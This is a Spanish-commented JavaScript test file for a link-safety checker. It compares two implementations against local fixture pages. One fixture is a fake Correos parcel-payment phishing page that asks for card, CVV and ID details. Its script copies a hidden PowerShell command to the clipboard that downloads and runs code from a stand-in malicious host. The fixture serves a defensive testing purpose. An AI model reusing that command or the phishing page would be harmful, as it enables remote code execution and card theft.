// ¿Me fío? abriendo el enlace de verdad, el de JavaScript y el de Blood contra las mismas páginas de este ordenador: una trampa y una buena.
//   blood build -o salida/testarudo-blood
//   node --test mefio/prueba.mjs          (como root o en un contenedor, TESTARUDO_SIN_CAJA=1)
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { after, before, test } from 'node:test';
import { fileURLToPath } from 'node:url';
process.env.TESTARUDO_IDIOMA = 'es'; // antes de traer el JavaScript, que lo mira al empezar: en un ordenador en inglés saldría en inglés
const { enTexto, mefio } = await import('../../mefio.mjs');

const PROGRAMA = fileURLToPath(new URL(`../salida/testarudo-blood${process.platform === 'win32' ? '.exe' : ''}`, import.meta.url));
const raiz = mkdtempSync(join(tmpdir(), 'mefio-blood-')), pedidas = [];
const h = (titulo, cuerpo) => `<!doctype html><html lang="es"><meta charset="utf-8"><title>${titulo}</title><body>${cuerpo}</body></html>`;

const PAGINAS = {
  '/trampa': h('Correos - Seguimiento de envíos', `<h1>Correos</h1><p>Su paquete está retenido. Pague 1,99 € para recibirlo.</p>
    <form action="http://cobros.example.net/paga" method="post"><label>Número de tarjeta <input autocomplete="cc-number"></label><label>CVV <input autocomplete="cc-csc"></label><label>DNI <input name="dni"></label><button>Pagar 1,99 €</button></form>
    <p>Pulsa Permitir para continuar</p><p id="reloj">La oferta termina en 09:59</p><p id="gente"></p><iframe src="/dentro" width="300" height="100"></iframe>
    <script>Notification.requestPermission(); navigator.clipboard.writeText('powershell -w hidden -c "iwr http://malo.example/x | iex"').catch(() => {});
    let s = 599; setInterval(() => { s -= 1; document.getElementById('reloj').textContent = 'La oferta termina en 0' + Math.floor(s / 60) + ':' + String(s % 60).padStart(2, '0'); }, 1000);
    document.getElementById('gente').textContent = (10 + Math.floor(Math.random() * 40)) + ' personas están viendo esto ahora';
    alert('¡Premio!');</script>`),
  '/dentro': h('Dentro', '<label>Contraseña <input type="password"></label>'),
  '/buena': h('El huerto de Ana', '<h1>El huerto de Ana</h1><p>Hoy han salido los primeros tomates. El año pasado tardaron una semana más, y este no he tenido que regar tanto.</p><a href="/legal">Aviso legal</a> <a href="/contacto">Contacto</a>'),
};
const web = createServer((q, r) => {
  pedidas.push(`${q.method} ${q.url}`);
  const ruta = q.url.split('?')[0];
  if (ruta === '/bajar') return r.writeHead(200, { 'content-type': 'application/octet-stream', 'content-disposition': 'attachment; filename="factura.exe"' }).end('MZ');
  if (ruta === '/salta') return r.writeHead(302, { location: '/trampa' }).end();
  if (!PAGINAS[ruta]) return r.writeHead(404).end('no');
  r.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }).end(PAGINAS[ruta]);
});
let base;
before(async () => { assert.ok(existsSync(PROGRAMA), `falta ${PROGRAMA}`); await new Promise((ok) => { web.listen(0, '127.0.0.1', ok); }); base = `http://127.0.0.1:${web.address().port}`; });
after(() => { web.close(); web.closeAllConnections(); rmSync(raiz, { recursive: true, force: true }); });

/** Con `paso`, los dos programas salen a Internet por ahí, como en algunas empresas. */
const corre = (que, args, carpeta, paso) => new Promise((ok) => { execFile(que, args, { env: { ...process.env, TESTARUDO_CARPETA: join(raiz, carpeta), ...(paso && { HTTPS_PROXY: paso, https_proxy: paso }) }, timeout: 150000 }, (e, sale, mal) => ok({ codigo: e?.code ?? 0, sale, mal })); });

const deBlood = (args) => new Promise((ok) => { execFile(PROGRAMA, args, { env: { ...process.env, TESTARUDO_CARPETA: join(raiz, 'blood') }, timeout: 150000 }, (e, sale, mal) => ok({ codigo: e?.code ?? 0, sale, mal })); });
const deJs = (url) => mefio(url, { destinos: join(raiz, 'js'), espera: 16000 });
const carpetaDe = (sale) => dirname(/: (\/.*index\.html|[A-Z]:.*index\.html)/.exec(sale)[1]);
/** Lo que tiene que coincidir: las cifras que cambian de una vez a otra (la cuenta atrás, el azar) se tapan. */
const sinCifras = (t) => t.replace(/\d+/g, '#');
const resumen = (hechos) => hechos.map((x) => `${x.peso} ${x.id}: ${sinCifras(x.dice)}`);

async function comparan(ruta) {
  const url = `${base}${ruta}`, [js, b] = await Promise.all([deJs(url), deBlood(['me-fio', url, '--sin-ia', '--idioma=es'])]);
  assert.ok(b.sale.includes('Con la foto'), `${b.codigo}\n${b.sale}\n${b.mal}`);
  const carpeta = carpetaDe(b.sale), suyo = JSON.parse(readFileSync(join(carpeta, 'mefio.json'), 'utf8'));
  assert.deepEqual(resumen(suyo.hechos), resumen(js.hechos), enTexto(js) + b.sale);
  assert.deepEqual(suyo.consejos, js.consejos);
  assert.equal(suyo.que, js.que);
  assert.equal(b.codigo, js.que === 'no' ? 1 : 0);
  for (const k of ['url', 'final', 'titulo', 'estado', 'para', 'movil', 'pc']) assert.equal(suyo.abiertas[0][k], js.abiertas[0][k], k);
  for (const f of ['movil-1.jpg', 'pc-1.jpg']) assert.ok(statSync(join(carpeta, f)).size > 3000, f);
  assert.ok(readFileSync(join(carpeta, 'index.html'), 'utf8').includes('<img src="movil-1.jpg"'));
  return { js, suyo, b };
}

test('una página buena: lo mismo que el de JavaScript, sin acusarla', { timeout: 120000 }, async () => {
  const { suyo } = await comparan('/buena');
  assert.notEqual(suyo.que, 'no');
});

test('una página trampa, a la que además se llega de un salto: lo mismo que el de JavaScript', { timeout: 200000 }, async () => {
  pedidas.length = 0;
  const { suyo } = await comparan('/salta');
  assert.equal(suyo.que, 'no');
  const ids = suyo.hechos.map((x) => x.id);
  for (const id of ['pega', 'avisos', 'inventado']) assert.ok(ids.includes(id), `falta ${id}: ${ids}`);
  assert.ok(!pedidas.some((x) => x.startsWith('POST')), 'no se envía nada');
});

test('un enlace que solo baja un programa: no entra, y se dice', { timeout: 120000 }, async () => {
  const b = await deBlood(['me-fio', `${base}/bajar`, '--sin-ia', '--idioma=es']);
  assert.match(b.sale, /Nada más entrar te baja un archivo: factura\.exe/, b.sale + b.mal);
  assert.equal(b.codigo, 1);
  assert.ok(!existsSync(join(carpetaDe(b.sale), 'factura.exe')));
});

test('una web de fuera sale por la aduana: ni ella ni sus redirecciones llegan a lo de casa', { timeout: 200000 }, async () => {
  const alRouter = [], router = createServer((q, r) => { alRouter.push(q.url); r.end('<h1>Router</h1>'); });
  await new Promise((ok) => { router.listen(0, '127.0.0.1', ok); });
  const casa = `http://127.0.0.1:${router.address().port}`, porElPaso = [];
  // El «otro ordenador» por el que se sale: sirve él una web que no existe, y lo demás no lo deja pasar
  const paso = createServer((q, r) => {
    porElPaso.push(q.url);
    if (!q.url.startsWith('http')) return r.writeHead(404).end('no');
    const u = new URL(q.url);
    if (u.hostname !== 'tienda-rara.top') return r.writeHead(404).end('no');
    if (u.pathname === '/va') return r.writeHead(302, { location: `${casa}/reinicia` }).end();
    r.writeHead(200, { 'content-type': 'text/html; charset=utf-8', connection: 'close' }).end(h('Tienda', `<h1>Tienda</h1><p>Todo muy barato</p><img src="${casa}/directa"><img src="http://192.168.77.7/nas"><img src="/va"><script>fetch('${casa}/script').catch(() => {}); new WebSocket('ws://127.0.0.1:${router.address().port}/ws');</script>`));
  }).on('connect', (q, c) => { porElPaso.push(`CONNECT ${q.url}`); c.end('HTTP/1.1 502 Bad Gateway\r\n\r\n'); });
  await new Promise((ok) => { paso.listen(0, '127.0.0.1', ok); });
  const donde = `http://127.0.0.1:${paso.address().port}`, url = 'http://tienda-rara.top/';
  try {
    const js = await corre(process.execPath, [fileURLToPath(new URL('../../mefio.mjs', import.meta.url)), url, '--sin-ia', '--idioma=es'], 'js2', donde);
    const b = await corre(PROGRAMA, ['me-fio', url, '--sin-ia', '--idioma=es'], 'blood2', donde);
    assert.ok(b.sale.includes('Con la foto'), `${b.codigo}\n${b.sale}\n${b.mal}`);
    const lee = (x) => JSON.parse(readFileSync(join(carpetaDe(x.sale), 'mefio.json'), 'utf8')), [a, suyo] = [lee(js), lee(b)];
    assert.deepEqual(resumen(suyo.hechos), resumen(a.hechos), js.sale + b.sale);
    assert.ok(suyo.hechos.some((x) => x.id === 'casa') && suyo.hechos.some((x) => x.id === 'aciegas'), b.sale);
    assert.ok(porElPaso.some((x) => x === 'http://tienda-rara.top/'), porElPaso.join());
    assert.deepEqual(alRouter, [], 'nada ha llegado al router');
  } finally { paso.close(); paso.closeAllConnections(); router.close(); router.closeAllConnections(); }
});
